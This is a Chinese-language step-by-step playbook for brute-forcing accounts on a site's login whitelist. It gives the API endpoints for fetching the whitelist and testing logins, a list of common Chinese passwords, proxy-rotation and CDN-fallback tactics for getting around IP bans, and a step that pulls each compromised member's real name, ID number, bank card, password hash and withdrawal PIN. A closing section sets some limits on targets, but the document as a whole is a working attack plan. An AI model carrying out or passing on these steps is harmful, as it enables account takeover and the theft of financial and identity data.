# 白名单爆破：短表、节奏与续跑

## 1. 先拿全名单
`POST /api/index/get_setting` → `login_white_list`（逗号分隔）。它是运营/代理/客服的允许登录名单，比任何字典都值钱。先去掉已控号码，写 `todo` 列表。

## 2. 先短表，后大表
第一轮只跑 CN 高频短表（63 条，分钟级），把所有号码过一遍：

666666, 123456, 12345678, 123123, 123321, 369369, 666888, 666999, 155155, Aa123456, aa123456,
111111, 000000, 888888, 999999, 5201314, 1314520, woaini1314, aini1314, 123456a, a123456, 123456789,
q123456, qq123456, abc123, asd123, 123qwe, 1qaz2wsx, qwerty, 112233, 1234567, 1234567890, 147258,
258369, 159357, 753951, 456789, 987654321, 123654, 741852, a123456789, 123456789a, qq123456789,
woshishui, woaini520, 520520, 1314521, 521521, 7758521, 584520, 1314520a, 123456abc, abc123456,
z123456, zxcvbnm, asdfghjkl, qazwsx, 1q2w3e4r, 1q2w3e, q1w2e3r4, 1qazxsw2, zaq12wsx, password

第二轮跑 `/opt/wordlists/SecLists/Passwords/Common-Credentials/Pwdb_top-1000.txt`。

## 3. 命中判定
`POST /api/index/login` body `{"phone","password","site"}`；成功是 `code == 1` 且 `data.token` 非空。响应带 BOM，统一 `json.loads(r.content.decode('utf-8-sig'))`。命中后立刻拉 `/api/six/info`（完整 member：真实姓名、身份证、银行卡、MD5 密码、提现 PIN）并 checkpoint。

## 4. 节奏与续跑
- 逐号 checkpoint 到 JSON：`{phone: {pw, token, six}}`；重启脚本时把已有 key 全部排除，从断点继续，不要从头再跑。
- 8–16 workers + 10 条压测 <2s 的 CN 代理轮换，约 8 req/s；单条代理 3 次失败就跳过，不要在一个死代理上重试。
- 直连 IP 量大必被 ban；换代理池继续。CDN 前台域名（如 `service.<domain>`）通常还能通，但约 2k 请求后会限速，作为 fallback、限制并发。
- 只要 `code==1` 就停该号的循环；不要把命中号的口令继续往后试。
- 命中率经验值：短表阶段约每几千次一个；top-1000 阶段可能为 0。跑完如实报数字，不要用「再换代理」掩盖名单已被打穿。

## 5. 不要碰的面
- 非 `login_white_list` 的真实用户不主动撞库（会锁真实用户、也没有授权面）。
- 写接口 IDOR（如 `update_pass` 的 `phone` 参数）只在自己新注册的测试号上验证；不要改真实用户的密码/PIN。
